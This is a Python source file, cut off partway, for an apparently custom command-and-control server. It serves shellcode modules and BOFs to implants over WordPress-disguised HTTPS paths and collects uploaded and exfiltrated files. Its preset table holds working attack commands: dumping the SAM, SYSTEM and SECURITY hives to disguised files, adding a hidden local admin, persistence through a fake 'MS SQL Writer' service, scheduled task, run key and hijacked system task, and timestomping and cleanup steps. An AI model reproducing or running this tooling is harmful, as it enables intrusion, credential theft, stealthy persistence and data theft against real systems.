import http.server
import re
import ssl
import struct
import sys
import os
import tempfile
import threading
import base64
import time
import random
from rich.console import Console
from rich.markup import escape
from rich.table import Table
from rich.text import Text
from prompt_toolkit import PromptSession
from prompt_toolkit.completion import WordCompleter
from prompt_toolkit.lexers import Lexer
from prompt_toolkit.styles import Style
from prompt_toolkit.patch_stdout import patch_stdout
from prompt_toolkit.formatted_text import FormattedText
from prompt_toolkit.application.current import get_app_or_none

console = Console(highlight=False)

import UIbanners
banner_options = [
    UIbanners.ghost_banner,
    UIbanners.death_banner_1,
    UIbanners.death_banner_2,
    UIbanners.skull_banner_1,
    UIbanners.rose_banner_1,
    UIbanners.ghost_banner_2,
    UIbanners.night_banner,
    UIbanners.ghost_banner_3,
    UIbanners.warrior_banner,
    UIbanners.skull_banner_2,
    UIbanners.spy_banner,
    UIbanners.propoganda_banner_1,
    UIbanners.tank_banner,
]
banner = random.choice(banner_options)

logo = "( メ - メ )"
logo_2 = "†₊ ⊹♱𓉸"
home_logo = "⾕"

HOST = '0.0.0.0'
PORT = 443
CERT_FILE = 'cert.pem'
KEY_FILE = 'key.pem'
PAYLOAD_KEY_FILE = 'key' 
CA_BUNDLE_FILE = 'ca-bundle.crt'
CA_BUNDLE_ROUTE = '/wp-includes/certificates/ca-bundle.crt'
DOMAIN = "192.168.1.66"
CA_BUNDLE_SERVING = False

SESSION_PROMPT_TEMPLATE = "𓊆{}𓊇 ♛ ► "
BASE_PROMPT = f"{home_logo} ► "

SESSIONS = {}
SESSION_LOCK = threading.Lock()
CURRENT_SESSION_ID = None
ACTIVE_LISTENERS = []
ACTIVE_LISTENERS_LOCK = threading.Lock()

_MOUSE_DIR = os.path.dirname(os.path.abspath(__file__))
# Staged wire format: tag (1) + uint32 LE total_staged (4) + donut shellcode.
# total_staged must equal 5 + len(donut). Cap matches asm execute_assembly (cmp eax, 0x10000000).
_EXECASM_MAX_STAGED = 0x10000000
_ADJECTIVES_PATH = os.path.join(_MOUSE_DIR, 'adjectives.txt')
_ENOUNS_PATH = os.path.join(_MOUSE_DIR, 'enouns.txt')
_SESSION_WORDS = None
_SESSION_WORDS_LOCK = threading.Lock()


def _execasm_resolve_tool(user_arg):
    raw = user_arg.strip()
    norm = raw.replace("\\", "/")

    if os.path.isabs(raw):
        ap = os.path.abspath(raw)
        if os.path.exists(ap):
            n = ap.replace("\\", "/")
            if n.startswith("/tools/"):
                rel = n[7:].lstrip("/")
            else:
                rel = os.path.basename(ap)
            return ap, "/tools/" + rel
        return None, raw

    rel = norm.lstrip("/")
    if rel.startswith("tools/"):
        rel = rel[6:]
    display = "/tools/" + rel

    for c in (os.path.join(_MOUSE_DIR, "tools", rel), os.path.join("/tools", rel)):
        ap = os.path.abspath(c)
        if os.path.exists(ap):
            return ap, display
    return None, display


def _resolve_bof_file(user_arg):
    raw = user_arg.strip()
    if os.path.isabs(raw) and os.path.exists(raw):
        return raw
    if os.path.exists(raw):
        return os.path.abspath(raw)
    rel = raw.lstrip('/')
    if rel.startswith('bofs/'):
        rel = rel[5:]
    candidate = os.path.join(_MOUSE_DIR, 'bofs', rel)
    if os.path.exists(candidate):
        return candidate
    return None


def _pack_bof_args(arg_parts):
    buf = b''
    for part in arg_parts:
        if ':' not in part:
            continue
        typ, _, val = part.partition(':')
        if typ == 'str':
            enc = val.encode('utf-8') + b'\x00'
            buf += struct.pack('<I', len(enc)) + enc
        elif typ == 'wstr':
            enc = val.encode('utf-16le') + b'\x00\x00'
            buf += struct.pack('<I', len(enc)) + enc
        elif typ == 'int':
            buf += struct.pack('<i', int(val, 0))
        elif typ == 'short':
            buf += struct.pack('<h', int(val, 0))
        elif typ == 'bin':
            data = bytes.fromhex(val)
            buf += struct.pack('<I', len(data)) + data
    if not buf:
        return b''
    return struct.pack('<I', 4 + len(buf)) + buf


def _load_session_word_lists():
    adj, nouns = [], []
    try:
        with open(_ADJECTIVES_PATH, encoding='utf-8', errors='replace') as f:
            adj = [line.strip() for line in f if line.strip()]
    except OSError:
        pass
    try:
        with open(_ENOUNS_PATH, encoding='utf-8', errors='replace') as f:
            nouns = [line.strip() for line in f if line.strip()]
    except OSError:
        pass
    return adj, nouns


def _session_words():
    global _SESSION_WORDS
    with _SESSION_WORDS_LOCK:
        if _SESSION_WORDS is None:
            _SESSION_WORDS = _load_session_word_lists()
        return _SESSION_WORDS


def _alloc_session_id():
    adj, nouns = _session_words()
    if not adj or not nouns:
        alphabet = 'abcdefghijklmnopqrstuvwxyz'
        while True:
            sid = ''.join(random.choices(alphabet, k=8))
            if sid not in SESSIONS:
                return sid, sid
    while True:
        raw = f"{random.choice(adj)}{random.choice(nouns)}"
        sid = raw.lower()
        if sid not in SESSIONS:
            return sid, raw


def _alloc_listener_name():
    with ACTIVE_LISTENERS_LOCK:
        existing = {str(listener.get('name', '')).lower() for listener in ACTIVE_LISTENERS}
    adj, nouns = _session_words()
    if not adj or not nouns:
        alphabet = 'abcdefghijklmnopqrstuvwxyz'
        while True:
            name = ''.join(random.choices(alphabet, k=8))
            if name.lower() not in existing:
                return name
    while True:
        raw = f"{random.choice(adj)}{random.choice(nouns)}"
        if raw.lower() not in existing:
            return raw


BEACON_PATH = '/share/wp-content/files/'
PIPES_PATH = '/share/wp-content/data'
RESULTS_PATH = '///results'
ALT_RESULTS_PATH = '/results'
# Must match asm-pipes chunked POST flush threshold (full buffer before intermediate POST).
RESULTS_CHUNK_BYTES = 4096
UPLOAD_PATH = '/post/data/upload'
EXFIL_CHUNK_PATH = '/post/data/exfil'
INDEX_FILE = 'index.html'
MODULES_DIR = 'modules'
PROMPT_STYLE = "grey50"
MODULES = {}
BOFS = {}
DEBUG_C2_PATHS = False
_LAST_DEBUG_REQUEST_AT = {}

MODULE_DESC = {
    'whoami':'return token user',
    'pid':'current process id',
    'hostname':'get computer name',
    'tokeninfo':'check if token is elevated',
    'pipes':     'exec commands and capture output',
    'logged-in': 'WTS session users',
    'procname': 'implant process name',
    'dumphives': 'dump registry hives',
    'exfil': 'exfiltrate files',
    'stomp':     'timestomp preset paths',
    'newadmin':   'hidden local admin',
    'runkey':     'create autorun key in registry',
    'kill':'commit suicide',
    'killall':'kill all sqlwriter processes',
    'shutdown':'initiate a system shutdown',
}

wmi_del_cmd = r"""powershell.exe -WindowStyle Hidden -nop -c "$ErrorActionPreference='SilentlyContinue'; Get-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding | Where-Object { $_.Filter -like '*MS SQL Writer*' -or $_.Consumer -like '*MS SQL Writer*' } | Remove-CimInstance -ErrorAction SilentlyContinue; Get-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer | Where-Object Name -like 'MS SQL Writer*' | Remove-CimInstance -ErrorAction SilentlyContinue; Get-CimInstance -Namespace root/subscription -ClassName __EventFilter | Where-Object Name -like 'MS SQL Writer*' | Remove-CimInstance -ErrorAction SilentlyContinue" """

PRESETS = {
    'ppid': 'powershell -nop -c "$a=Get-CimInstance Win32_Process;$m=$a|?{$_.ProcessId -eq $PID};$c=$a|?{$_.ProcessId -eq $m.ParentProcessId};$h=$a|?{$_.ProcessId -eq $c.ParentProcessId};$h.Name+\' PID:\'+[string]$h.ProcessId"',
    'info': 'hostname & whoami & systeminfo',
    'ps': 'tasklist /v',
    'netstat': 'netstat -ano',
    'env': 'set',
    'drives': 'fsutil fsinfo drives',
    'ip': 'ipconfig',
    'users': 'net user',
    'admins': 'net localgroup administrators',
    'groups':'net localgroup',
    'shares': 'net share',
    'arp': 'arp -a',
    'av': 'sc query Windefend',
    'priv': 'whoami /priv',
    'ls':'dir',
    'time':'time /t & date /t',

    'sysinfo:hardware':'wmic cpu get name & wmic path win32_VideoController get name & wmic computersystem get totalphysicalmemory & wmic memorychip get capacity,speed,manufacturer,partnumber & wmic diskdrive get model,size & wmic baseboard get manufacturer,product & wmic bios get smbiosbiosversion',
    'sysinfo:displays':'wmic path Win32_DesktopMonitor get Name,ScreenHeight,ScreenWidth,MonitorType',

    'wmi:list':'powershell.exe -WindowStyle Hidden -nop -c "Get-CimInstance -Namespace root/subscription -ClassName __EventFilter | Select Name,Query,EventNamespace; Get-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer | Select Name,CommandLineTemplate,ExecutablePath; Get-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding | Select Filter,Consumer"',
    'wmi:del':wmi_del_cmd,
    
    'dir:users':'dir c:\\users',
    'dir:programdata':'dir c:\\Programdata',
    'dir:events':'dir c:\\Programdata\\Events',
    'dir:tasks':'dir c:\\Windows\\Tasks',
    'dir:resources':'dir C:\\Windows\\Resources',

    'list:group':'net localgroup',
    
    'man:dumphives':'(if exist "C:\\ProgramData\\Events" rmdir /s /q "C:\\ProgramData\\Events") & mkdir "C:\\ProgramData\\Events" & reg save hklm\\sam C:\\ProgramData\\Events\\Jobs.evt /y & reg save hklm\\system C:\\ProgramData\\Events\\Logs.evt /y & reg save hklm\\security C:\\ProgramData\\Events\\Errors.evt /y',
    
    'mkdir:tasks':'if not exist "C:\\ProgramData\\Tasks" mkdir "C:\\ProgramData\\Tasks"',
    'clean:events':'if exist "C:\\ProgramData\\Events" rmdir /s /q "C:\\ProgramData\\Events"',
    'clean:tasks':'if exist "C:\\ProgramData\\Tasks" rmdir /s /q "C:\\ProgramData\\Tasks"',
    'clean:user':'net user LocalSvc /delete',
    'pskill':'taskkill /PID',
    'sql:list':'tasklist /FI "IMAGENAME eq sqlwriter.exe"',

    'svc:list':'sc query type= service state= all',
    'svc:create':'sc create SQLWriter type= own start= auto error= ignore binpath= C:\\Windows\\Resources\\sqlwriter.exe displayname= "MS SQL Writer"',
    'svc:delete':'sc delete SQLWriter',
    'svc:start':'sc start SQLWriter',
    'svc:stop':'sc stop SQLWriter',
    'svc:query':'sc query',

    'schtasks:create':'schtasks /create /tn "MS SQL Writer" /tr "C:\\Windows\\Resources\\sqlwriter.exe" /rl HIGHEST /ru SYSTEM /sc ONCE /st 23:45 /f',
    'schtasks:delete':'schtasks /delete /tn "MS SQL Writer" /f',
    'schtasks:run':'schtasks /run /tn "MS SQL Writer"',
    'schtasks:list':'schtasks /query /v /FO csv',
    'schtasks:startup':'schtasks /Query /V /FO csv | findstr /I "At startup"',
    'schtasks:change':'schtasks /Change /TN "\\Microsoft\\Windows\\Wininet\\CacheTask" /TR "C:\\Windows\\Resources\\sqlwriter.exe" ',
    'schtasks:backup':'schtasks /Query /TN "\\Microsoft\\Windows\\Wininet\\CacheTask" /XML > C:\\Windows\\Tasks\\CacheTask.xml',
    'schtasks:restore':'schtasks /delete /tn "\\Microsoft\\Windows\\Wininet\\CacheTask" /f & schtasks /Create /XML "C:\\Windows\\Tasks\\CacheTask.xml" /tn "\\Microsoft\\Windows\\Wininet\\CacheTask"',
    'schtasks:enable':'schtasks /ENABLE',
    'schtasks:disable':'schtasks /DISABLE',


    'reg:token':'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v LocalAccountTokenFilterPolicy',
    'reg:runkey':'reg query "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"',
    'reg:killvm':'reg delete "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run" /v "VMware User Process" /f',
    'reg:fixvm':'reg add "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "VMware User Process" /t REG_SZ /d "\\\"C:\\Program Files\\VMware\\VMware Tools\\vmtoolsd.exe\\\" -n vmusr" /f',
    'clean:runkey':'reg delete "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run" /v "MS SQL Writer" /f',
    'clean:backup':'del C:\\Windows\\Tasks\\CacheTask.xml',
}


def _parse_argv(argv):
    global DEBUG_C2_PATHS
    args = list(argv[1:])
    if '--debug' in args:
        DEBUG_C2_PATHS = True
        args.remove('--debug')
    return args

def load_modules():
    MODULES.clear()
    if not os.path.isdir(MODULES_DIR):
        return
    for f in os.listdir(MODULES_DIR):
        if f.endswith('.bin'):
            name = f[:-4].lower()
            MODULES[name] = os.path.join(MODULES_DIR, f)


def load_bofs():
    BOFS.clear()
    bofs_dir = os.path.join(_MOUSE_DIR, 'bofs')
    if not os.path.isdir(bofs_dir):
        return
    for f in os.listdir(bofs_dir):
        if f.endswith('.o'):
            name = f[:-2].lower()
            BOFS[name] = os.path.join(bofs_dir, f)


class Session:
    def __init__(self, session_id, ip, display_id=None, pipe_tag=None):
        now = time.time()
        self.id = session_id
        self.display_id = display_id if display_id is not None else session_id
        self.ip = ip
        self.pipe_tag = pipe_tag
        self.first_seen = now
        self.last_checkin = now
        self.task_queue = []
        self.cmd_queue = []
        self.mode = 'raw'
        self.pending_task = None
        self.pending_task_announced = False
        self.fingerprinted = False
        self.hostname = ''
        self.domain = ''
        self.user = ''
        self.os = ''
        self.boot = ''
        self.locale = ''
        self.pid = ''
        self.loaded_modules = set()
        self.cmd_capable = pipe_tag is not None
        self.cmd_output_pending = ''
        self.exfil_pending = bytearray()
        self.exfil_file_name = None
        self.results_post_seq = 0

    def checkin(self):
        self.last_checkin = time.time()

def get_session_by_ip(ip, pipe_tag=None):
    for s in SESSIONS.values():
        if s.ip == ip and s.pipe_tag == pipe_tag:
            return s
    return None


def get_any_session_by_ip(ip):
    for s in SESSIONS.values():
        if s.ip == ip:
            return s
    return None


def _extract_pipe_tag(path, base_path):
    if path == base_path:
        return ''
    prefix = base_path + '/'
    if not path.startswith(prefix):
        return None
    tag = path[len(prefix):]
    if re.fullmatch(r"[A-Za-z0-9](?:[A-Za-z0-9-]{0,15})", tag):
        return tag
    return None


def _sanitize_header_filename(raw_name):
    name = str(raw_name or 'unknown_file')
    if '\x00' in name:
        name = name.split('\x00', 1)[0]
    name = name.strip().strip('\r\n\t ')
    if not name:
        name = 'unknown_file'
    return os.path.basename(name) or 'unknown_file'


def _dedupe_output_path(download_dir, file_name):
    base, ext = os.path.splitext(file_name)
    candidate = os.path.join(download_dir, file_name)
    if not os.path.exists(candidate):
        return candidate
    idx = 2
    while True:
        name = f"{base}_{idx}{ext}"
        candidate = os.path.join(download_dir, name)
        if not os.path.exists(candidate):
            return candidate
        idx += 1


def _extract_results_tag(path):
    tag = _extract_pipe_tag(path, RESULTS_PATH)
    if tag is not None:
        return tag
    tag = _extract_pipe_tag(path, ALT_RESULTS_PATH)
    if tag is not None:
        return tag
    tag = _extract_pipe_tag(path, '/share/wp-content/themes')
    if tag is not None:
        return tag
    tag = _extract_pipe_tag(path, '/share/wp-content/plugins')
    if tag is not None:
        return tag
    tag = _extract_pipe_tag(path, '/share/wp-content/blog')
    if tag is not None:
        return tag
    return _extract_pipe_tag(path, '/share/wp-content/sites/1')


def _assign_pipe_session(ip, pipe_tag):
    session = get_session_by_ip(ip, pipe_tag)
    if session is not None:
        return session, False
    for s in SESSIONS.values():
        if s.ip == ip and s.pipe_tag is None and not s.cmd_capable:
            s.pipe_tag = pipe_tag
            s.cmd_capable = True
            return s, False
    sid, disp = _alloc_session_id()
    session = Session(sid, ip, disp, pipe_tag=pipe_tag)
    SESSIONS[sid] = session
    return session, True


def _resolve_results_session(ip, result_tag):
    if result_tag != '':
        return _assign_pipe_session(ip, result_tag)

    tagged = [
        s for s in SESSIONS.values()
        if s.ip == ip and s.pipe_tag not in (None, '')
    ]
    if len(tagged) == 1:
        return tagged[0], False
    if len(tagged) > 1:
        tagged.sort(key=lambda s: s.last_checkin, reverse=True)
        return tagged[0], False

    base = get_session_by_ip(ip, '')
    if base is not None:
        return base, False

    return _assign_pipe_session(ip, result_tag)


def _display_pipe_tag(pipe_tag):
    if pipe_tag is None:
        return '-'
    if pipe_tag == '':
        return 'base'
    if pipe_tag == 'base':
        return 'base-tag'
    return pipe_tag


def log(msg):
    console.print(msg)


def _fmt_elapsed(sec):
    sec = max(0, int(sec))
    if sec < 60:
        return f"{sec}s"
    m, s = divmod(sec, 60)
    if m < 60:
        return f"{m}m {s}s"
    h, m = divmod(m, 60)
    return f"{h}h {m}m"


def _register_listener(name, host, port, tls_enabled=False, cert_file=None, key_file=None):
    listener = {
        'name': name,
        'host': host,
        'port': port,
        'tls_enabled': tls_enabled,
        'cert_file': cert_file,
        'key_file': key_file,
        'started_at': None,
        'server': None,
        'thread': None,
    }
    with ACTIVE_LISTENERS_LOCK:
        ACTIVE_LISTENERS.append(listener)
    return listener


def _listener_transport(listener):
    return 'https' if listener.get('tls_enabled') else 'http'


def _listener_bind(listener):
    return f"{listener['host']}:{listener['port']}"


def _build_listener_server(listener):
    httpd = C2Server((listener['host'], listener['port']), C2Handler)
    if listener.get('tls_enabled'):
        context = _make_ssl_context(listener['cert_file'], listener['key_file'])
        httpd.socket = context.wrap_socket(httpd.socket, server_side=True)
    try:
        sockname = httpd.socket.getsockname()
        listener['host'], listener['port'] = sockname[0], sockname[1]
    except OSError:
        pass
    return httpd


def _listener_serve(listener):
    server = listener.get('server')
    if server is None:
        return
    try:
        server.serve_forever()
    except Exception as e:
        log(
            f"[grey39][*] Listener {_listener_bind(listener)} stopped: {escape(str(e))}[/grey39]"
        )


def _listener_state(listener):
    server = listener.get('server')
    thread = listener.get('thread')
    if server is None:
        return 'stopped'
    if thread is None or not thread.is_alive():
        return 'stopped'
    sock = getattr(server, 'socket', None)
    if sock is None:
        return 'stopped'
    try:
        return 'running' if sock.fileno() >= 0 else 'stopped'
    except OSError:
        return 'stopped'


def _start_listener(listener):
    if _listener_state(listener) == 'running':
        return False, f"[𝒊] Listener {_listener_bind(listener)} is already running."
    old_server = listener.get('server')
    if old_server is not None:
        try:
            old_server.server_close()
        except OSError:
            pass
    try:
        httpd = _build_listener_server(listener)
    except OSError as e:
        listener['server'] = None
        listener['thread'] = None
        return False, f"[-] Failed to start listener {_listener_bind(listener)}: {e}"
    thread = threading.Thread(target=_listener_serve, args=(listener,), daemon=True)
    listener['server'] = httpd
    listener['thread'] = thread
    listener['started_at'] = time.time()
    thread.start()
    return True, f"[𝒊] Listening on {_listener_transport(listener)}://{_listener_bind(listener)}"


def _stop_listener(listener):
    if _listener_state(listener) != 'running':
        return False, f"[𝒊] Listener {_listener_bind(listener)} is already stopped."
    server = listener.get('server')
    thread = listener.get('thread')
    try:
        server.shutdown()
    finally:
        try:
            server.server_close()
        finally:
            if thread is not None:
                thread.join(timeout=2.0)
            listener['server'] = None
            listener['thread'] = None
    return True, f"[𝒊] Stopped listener {_listener_bind(listener)}"


def _resolve_listener_ref(ref):
    needle = ref.strip().lower()
    if not needle:
        return None
    with ACTIVE_LISTENERS_LOCK:
        listeners = list(ACTIVE_LISTENERS)
    if needle.isdigit():
        idx = int(needle) - 1
        if 0 <= idx < len(listeners):
            return listeners[idx]
        return None
    for listener in listeners:
        if str(listener.get('name', '')).lower() == needle:
            return listener
    return None


def _show_jobs():
    with ACTIVE_LISTENERS_LOCK:
        listeners = list(ACTIVE_LISTENERS)

    if not listeners:
        console.print("[-] No active listeners.", style="red3")
        return

    table = Table(border_style="grey35", header_style="grey50")
    table.add_column("Job", style="red3", justify="center")
    table.add_column("Name", style="grey74")
    table.add_column("Bind", style="sky_blue2")
    table.add_column("Transport", style="grey58")
    table.add_column("State", style="grey74")
    table.add_column("Uptime", style="grey50", justify="right")

    for idx, listener in enumerate(listeners, start=1):
        transport = _listener_transport(listener)
        bind = _listener_bind(listener)
        state = _listener_state(listener)
        started_at = listener.get('started_at')
        uptime = _fmt_elapsed(time.time() - started_at) if started_at and state == 'running' else '-'
        table.add_row(str(idx), listener['name'], bind, transport, state, uptime)

    console.print(table)


def _debug_c2_request(method, path, client_ip, route, tag=None, client_port=None):
    if not DEBUG_C2_PATHS:
        return
    now = time.time()
    key = (client_ip, client_port, route)
    prev = _LAST_DEBUG_REQUEST_AT.get(key)
    _LAST_DEBUG_REQUEST_AT[key] = now
    delta_text = "-" if prev is None else f"{now - prev:.1f}s"
    stamp = time.strftime("%H:%M:%S", time.localtime(now))
    tag_text = "-" if tag is None else _display_pipe_tag(tag)
    peer = f"{client_ip}:{client_port}" if client_port is not None else client_ip
    log(
        f"[grey39][dbg][/grey39] "
        f"[grey58]{stamp}[/grey58] "
        f"[grey50]{method}[/grey50] "
        f"[sky_blue2]{path}[/sky_blue2] "
        f"[grey58]from[/grey58] [grey74]{peer}[/grey74] "
        f"[grey58]route={route} tag={tag_text} dt={delta_text}[/grey58]"
    )


def _cwd_ca_bundle_path():
    return os.path.join(os.getcwd(), CA_BUNDLE_FILE)


_pending_lock = threading.Lock()
_pending_anim_stop = threading.Event()
_pending_anim_thread = None
_pending_frame = 0
_PENDING_BASE_FRAME = "⣀⣄⣤⣦⣶⣷⣿"
_PENDING_FRAMES = [''] + [
    _PENDING_BASE_FRAME[:i]
    for i in range(1, len(_PENDING_BASE_FRAME) + 1)
]


def _invalidate_prompt():
    app = get_app_or_none()
    if app is not None:
        app.invalidate()


def _pending_anim_loop():
    global _pending_frame
    while not _pending_anim_stop.wait(0.14):
        with _pending_lock:
            _pending_frame = (_pending_frame + 1) % len(_PENDING_FRAMES)
        _invalidate_prompt()


def _pending_anim_start_locked():
    global _pending_anim_thread, _pending_frame
    if _pending_anim_thread is not None and _pending_anim_thread.is_alive():
        return
    _pending_frame = 0
    _pending_anim_stop.clear()
    _pending_anim_thread = threading.Thread(target=_pending_anim_loop, daemon=True)
    _pending_anim_thread.start()


def _pending_anim_stop_locked():
    global _pending_anim_thread, _pending_frame
    _pending_anim_stop.set()
    _pending_anim_thread = None
    _pending_frame = 0


def _pending_n(session):
    pending_task_n = 1 if (session.pending_task and not session.pending_task_announced) else 0
    return len(session.cmd_queue) + len(session.task_queue) + pending_task_n


def _pending_ui_sync(session):
    global CURRENT_SESSION_ID
    if CURRENT_SESSION_ID is None or session.id != CURRENT_SESSION_ID:
        return
    n = _pending_n(session)
    with _pending_lock:
        if n <= 0:
            _pending_anim_stop_locked()
        else:
            _pending_anim_start_locked()
    _invalidate_prompt()


def _pending_ui_clear():
    with _pending_lock:
        _pending_anim_stop_locked()
    _invalidate_prompt()


def _parse_fingerprint(session, output):
    if 'OS Name:' not in output:
        return
    lines = [l.strip() for l in output.strip().splitlines() if l.strip()]
    try:
        got_host = False
        for l in lines:
            if l.startswith('OS Name:'):
                session.os = l.split(':', 1)[1].strip().replace('Microsoft ', '')
            elif l.startswith('System Boot Time:'):
                session.boot = l.split(':', 1)[1].strip()
            elif l.startswith('Domain:'):
                session.domain = l.split(':', 1)[1].strip()
            elif l.startswith('System Locale:'):
                session.locale = l.split(':', 1)[1].strip().split(';')[0]
            elif '\\' in l and not l.startswith('OS') and not l.startswith('System') and not session.user:
                session.user = l
            elif not got_host and not l.startswith('OS') and not l.startswith('System') and '\\' not in l and ':' not in l:
                session.hostname = l
                got_host = True
    except Exception:
        pass


_WHOAMI_ERR = frozenset({'OPN', 'GTI', 'LKP'})


def _apply_module_beacon_fields(session, path, decoded):
    """Fill Host / User / PID from module POST bodies; whoami puts full DOMAIN\\user in User only."""
    if not session or not decoded:
        return
    raw = decoded.strip()
    if not raw:
        return
    try:
        if path.startswith('/share/wp-content/blog/exfil'):
            return
        if path == '/share/wp-content/blog' or path.startswith('/share/wp-content/blog/'):
            if raw in _WHOAMI_ERR:
                return
            session.domain = ''
            session.user = raw
        elif path.startswith('/share/wp-content/sites/'):
            session.hostname = raw
        elif path.startswith('/share/wp-content/plugins'):
            if raw.isdigit():
                session.pid = raw
    except Exception:
        pass


class C2Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        pipe_tag = _extract_pipe_tag(self.path, PIPES_PATH)
        if self.path == BEACON_PATH or pipe_tag is not None:
            is_pipes = (pipe_tag is not None)
            client_ip = self.client_address[0]
            _debug_c2_request(
                "GET",
                self.path,
                client_ip,
                "pipes" if is_pipes else "stager",
                pipe_tag,
                self.client_address[1],
            )
            new_session = False
            with SESSION_LOCK:
                if is_pipes:
                    session, new_session = _assign_pipe_session(client_ip, pipe_tag)
                    session.loaded_modules.add('pipes')
                    session.cmd_capable = True
                else:
                    session = get_session_by_ip(client_ip)
                    if not session:
                        sid, disp = _alloc_session_id()
                        session = Session(sid, client_ip, disp)
                        SESSIONS[sid] = session
                        new_session = True
            if new_session:
                label = '[sky_blue2]pipes[/sky_blue2]' if is_pipes else '[grey58]stager[/grey58]'
                tag_text = ""
                if is_pipes:
                    shown_tag = _display_pipe_tag(session.pipe_tag)
                    if shown_tag != '-':
                        tag_text = f"[grey50]/{shown_tag}[/grey50]"
                # print new session
                log("\n")                        
                log(f"[red3]{logo.strip()}[/red3][grey58]   ┃   [/grey58][red3]{logo_2.strip()}  [/red3] [grey58]{session.display_id}{tag_text}: [/grey58][sky_blue2]{client_ip}[/sky_blue2] {label}")
                log("\n")
                if hasattr(C2Handler, '_pt_completer') and C2Handler._pt_completer:
                    C2Handler._pt_completer.words = (
                        COMMANDS + list(PRESETS.keys()) + list(MODULES.keys()) + list(BOFS.keys())
                        + [s.display_id for s in SESSIONS.values()]
                    )

            try:
                session.checkin()

                if session.task_queue:
                    task_file = session.task_queue.pop(0)
                    if os.path.exists(task_file):
                        log(f"[grey74][⊹] Sending module: {task_file}[/grey74]")
                        with open(task_file, "rb") as f:
                            payload = f.read()
                        self.send_response(200)
                        self.send_header('Content-type', 'application/octet-stream')
                        self.send_header('Content-Length', len(payload))
                        self.end_headers()
                        self.wfile.write(payload)
                        basename = os.path.basename(task_file)
                        pending = getattr(session, 'pending_label', None)
                        if pending:
                            label = pending
                            session.pending_label = None
                        elif basename.startswith('tmp'):
                            label = 'task'
                        else:
                            label = basename.replace('.bin', '')
                        session.pending_task = (task_file, label)
                        session.pending_task_announced = True
                        session.loaded_modules.add(label)
                        log(f"[grey74][♱] Sent: {label}[/grey74]\n")
                        _pending_ui_sync(session)
                        return
                    else:
                        log(f"[-] Task file not found: {task_file}")

                if is_pipes and session.cmd_capable and session.cmd_queue:
                    if session.cmd_output_pending:
                        log("[yellow][!] Discarding incomplete multi-part command output (new command)[/yellow]")
                    session.cmd_output_pending = ''
                    session.results_post_seq = 0
                    cmd = session.cmd_queue.pop(0)
                    cmd_bytes = cmd.encode('utf-8')
                    log(f"[grey74][⊹] Executing: {escape(cmd)}[/grey74]")
                    self.send_response(200)
                    self.send_header('Content-type', 'text/plain')
                    self.send_header('Content-Length', len(cmd_bytes))
                    self.send_header('Connection', 'keep-alive')
                    self.end_headers()
                    self.wfile.write(cmd_bytes)
                    return

                self.send_response(200)
                self.send_header('Content-type', 'application/octet-stream')
                self.send_header('Content-Length', 0)
                self.end_headers()
                return
            finally:
                _pending_ui_sync(session)

        log(f"[grey39][⊹] Request: {self.path} from {self.client_address[0]}[/grey39]")

        if self.path == CA_BUNDLE_ROUTE:
            ca_bundle_path = _cwd_ca_bundle_path()
            if CA_BUNDLE_SERVING and os.path.exists(ca_bundle_path):
                log(f"[grey39][⊹] Serving Zip: {ca_bundle_path}[/grey39]")
                with open(ca_bundle_path, "rb") as f:
                    data = f.read()
                self.send_response(200)
                self.send_header('Content-type', 'application/x-pem-file')
                self.send_header('Content-Length', len(data))
                self.end_headers()
                self.wfile.write(data)
                return
            if not CA_BUNDLE_SERVING:
                log(f"[-] CA bundle route disabled: {CA_BUNDLE_ROUTE}")
                self.send_error(404, "Not found")
                return
            log(f"[-] CA bundle not found: {ca_bundle_path}")
            self.send_error(404, "File not found")
            return

        if self.path == '/pages/1/static/file':
            if os.path.exists(PAYLOAD_KEY_FILE):
                log(f"[grey39][⊹] Serving Key: {PAYLOAD_KEY_FILE}[/grey39]")
                with open(PAYLOAD_KEY_FILE, "rb") as f:
                    data = f.read()
                self.send_response(200)
                self.send_header('Content-type', 'application/x-pem-file')
                self.send_header('Content-Length', len(data))
                self.end_headers()
                self.wfile.write(data)
                return
            else:
                log(f"[-] Key file not found: {PAYLOAD_KEY_FILE}")
                self.send_error(404, "File not found")
                return

        if self.path == '/':
            if os.path.exists(INDEX_FILE):
                with open(INDEX_FILE, "rb") as f:
                    content = f.read()
                self.send_response(200)
                self.send_header('Content-type', 'text/html')
                self.send_header('Content-Length', len(content))
                self.end_headers()
                self.wfile.write(content)
                return
            else:
                 self.send_error(404, "Not found")
                 return

        self.send_error(404, "Not found")

    def do_POST(self):
        if self.path == UPLOAD_PATH:
            _debug_c2_request("POST", self.path, self.client_address[0], "upload", client_port=self.client_address[1])
            try:
                content_length = int(self.headers.get('Content-Length', 0))
                file_name = _sanitize_header_filename(self.headers.get('X-File-Name', 'unknown_file'))
                file_data = self.rfile.read(content_length)
                
                client_ip = self.client_address[0]
                session = get_any_session_by_ip(client_ip)
                session_id = session.id if session else "unknown"
                
                download_dir = f"downloads/{session_id}"
                if not os.path.exists(download_dir):
                    os.makedirs(download_dir)
                    
                file_path = _dedupe_output_path(download_dir, file_name)
                with open(file_path, "wb") as f:
                    f.write(file_data)
                    
                log(f"[grey58][⊹] Downloaded: {file_name} -> {file_path}[/grey58]")
                
                self.send_response(200)
                self.send_header('Content-Type', 'text/plain')
                self.send_header('Content-Length', '0')
                self.end_headers()
            except Exception as e:
                if "violation of protocol" not in str(e):
                    log(f"[red][-] Upload failed: {e}[/red]")
            return

        exfil_tag = _extract_pipe_tag(self.path, EXFIL_CHUNK_PATH)
        if exfil_tag is not None:
            _debug_c2_request(
                "POST",
                self.path,
                self.client_address[0],
                "exfil",
                exfil_tag or "-",
                self.client_address[1],
            )
            try:
                content_length = int(self.headers.get('Content-Length', 0))
                output = self.rfile.read(content_length) if content_length > 0 else b''
                raw_file_name = self.headers.get('X-File-Name')
                file_name = _sanitize_header_filename(raw_file_name or 'unknown_file')
                log(
                    f"[grey50][𝒊] exfil header X-File-Name raw={escape(repr(raw_file_name))} "
                    f"sanitized={escape(repr(file_name))}[/grey50]"
                )
